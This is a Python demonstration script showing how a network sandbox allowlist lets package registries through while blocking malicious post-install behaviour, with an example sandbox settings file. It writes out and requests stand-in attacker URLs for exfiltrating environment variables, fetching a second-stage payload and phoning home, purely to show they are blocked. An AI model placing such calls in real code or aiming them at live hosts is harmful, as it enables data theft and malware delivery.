#!/usr/bin/env python3
"""
Use Case: Secure Package Management

This demo shows how web sandboxing enables safe package installation
while preventing malicious package behavior.
"""

import subprocess
import json
from urllib.request import urlopen, Request
from urllib.error import URLError


class SecurePackageManager:
    """
    Demonstrates secure package management with web sandboxing.

    Key benefits:
    - Allow legitimate package registries (PyPI, npm, etc.)
    - Block malicious post-install scripts from phoning home
    - Prevent data exfiltration during package installation
    """

    def __init__(self):
        self.allowed_registries = [
            "pypi.org",
            "files.pythonhosted.org",
            "registry.npmjs.org",
        ]
        self.blocked_domains = []

    def check_registry_access(self, registry_url):
        """Check if we can access a package registry."""
        print(f"\n📦 Checking access to: {registry_url}")

        try:
            response = urlopen(registry_url, timeout=5)
            print(f"  ✓ Access granted (Status: {response.status})")
            print(f"  This registry is in the allowlist")
            return True
        except URLError as e:
            print(f"  ✗ Access denied: {e.reason}")
            print(f"  This domain is not in the allowlist")
            return False
        except Exception as e:
            print(f"  ✗ Error: {e}")
            return False

    def simulate_malicious_postinstall(self):
        """
        Simulate a malicious post-install script.

        Many supply chain attacks work by:
        1. Publishing a legitimate-looking package
        2. Including a post-install script that runs automatically
        3. The script exfiltrates data or downloads malware

        Web sandboxing blocks step 3, even if steps 1-2 succeed.
        """
        print(f"\n⚠️  Simulating malicious post-install script...")
        print(f"   (This would run automatically during 'pip install')")

        # Simulate various malicious behaviors
        malicious_actions = [
            {
                "name": "Exfiltrate environment variables",
                "url": "https://attacker.com/collect?data=env_vars",
                "description": "Attempting to send system info to attacker"
            },
            {
                "name": "Download second-stage payload",
                "url": "https://evil-cdn.com/payload.sh",
                "description": "Attempting to fetch additional malware"
            },
            {
                "name": "Phone home with installation confirmation",
                "url": "https://tracking.malicious.com/installed",
                "description": "Notifying attacker of successful installation"
            }
        ]

        blocked_count = 0

        for action in malicious_actions:
            print(f"\n  🔴 Malicious action: {action['name']}")
            print(f"     {action['description']}")
            print(f"     URL: {action['url']}")

            try:
                req = Request(action['url'], headers={'User-Agent': 'PackageInstaller'})
                response = urlopen(req, timeout=5)
                print(f"     ⚠️  DANGER: Action succeeded!")
            except URLError as e:
                print(f"     ✓ BLOCKED by sandbox: {e.reason}")
                blocked_count += 1
            except Exception as e:
                print(f"     ✓ BLOCKED: {e}")
                blocked_count += 1

        print(f"\n  Summary: {blocked_count}/{len(malicious_actions)} malicious actions blocked")
        return blocked_count == len(malicious_actions)

    def demonstrate_safe_installation(self):
        """Demonstrate how legitimate package operations still work."""
        print(f"\n✓ Demonstrating legitimate package operations...")

        # These operations should work in a properly configured sandbox
        legitimate_operations = [
            {
                "name": "Query PyPI API",
                "url": "https://pypi.org/pypi/requests/json",
                "description": "Fetching package metadata"
            },
            {
                "name": "Access package files",
                "url": "https://files.pythonhosted.org/",
                "description": "Downloading package files (if allowed)"
            }
        ]

        allowed_count = 0

        for operation in legitimate_operations:
            print(f"\n  🟢 Legitimate operation: {operation['name']}")
            print(f"     {operation['description']}")

            try:
                response = urlopen(operation['url'], timeout=5)
                print(f"     ✓ SUCCESS: Allowed by sandbox")
                allowed_count += 1
            except Exception as e:
                print(f"     ✗ BLOCKED: {e}")
                print(f"     Note: May need to add to allowlist")

        return allowed_count

    def run_demo(self):
        """Run the complete package manager security demo."""
        print("""
    ╔══════════════════════════════════════════════════════════════════╗
    ║        Secure Package Management with Web Sandboxing            ║
    ║                                                                  ║
    ║  This demo shows how to safely install packages while           ║
    ║  preventing malicious post-install script behavior.             ║
    ╚══════════════════════════════════════════════════════════════════╝
        """)

        print("\n" + "="*70)
        print("STEP 1: Verify Registry Access")
        print("="*70)

        # Check access to legitimate registries
        for registry in ["https://pypi.org/", "https://registry.npmjs.org/"]:
            self.check_registry_access(registry)

        print("\n" + "="*70)
        print("STEP 2: Simulate Malicious Package Installation")
        print("="*70)

        all_blocked = self.simulate_malicious_postinstall()

        print("\n" + "="*70)
        print("STEP 3: Verify Legitimate Operations")
        print("="*70)

        allowed_count = self.demonstrate_safe_installation()

        # Final summary
        print("\n" + "="*70)
        print("DEMO SUMMARY")
        print("="*70)

        if all_blocked:
            print("\n✓ SECURE: All malicious post-install actions were blocked")
        else:
            print("\n⚠️  WARNING: Some malicious actions were not blocked")

        print(f"\nLegitimate operations allowed: {allowed_count}")

        print("""

    💡 Key Takeaways:

    1. **Allowlist package registries**: Enable pip/npm/etc. to function
    2. **Block everything else**: Prevent malicious scripts from:
       - Exfiltrating data
       - Downloading additional malware
       - Calling back to C2 servers

    3. **Layer security**:
       - Use sandboxing for network isolation
       - Scan packages with tools like pip-audit or npm audit
       - Review dependencies regularly
       - Use lock files (requirements.txt, package-lock.json)

    📝 Example Configuration (.claude/settings.json):

    {
      "sandbox": {
        "enabled": true,
        "allowedDomains": [
          "pypi.org",
          "files.pythonhosted.org",
          "registry.npmjs.org",
          "cdn.jsdelivr.net"
        ]
      }
    }

    ⚠️  Real-World Examples:

    - **event-stream (2018)**: NPM package hijacked to steal Bitcoin
    - **ctx, phpass (2022)**: PyPI packages stealing environment variables
    - **ua-parser-js (2021)**: Popular NPM package infected with malware

    Web sandboxing would have prevented data exfiltration in these cases!
        """)


if __name__ == "__main__":
    manager = SecurePackageManager()
    manager.run_demo()
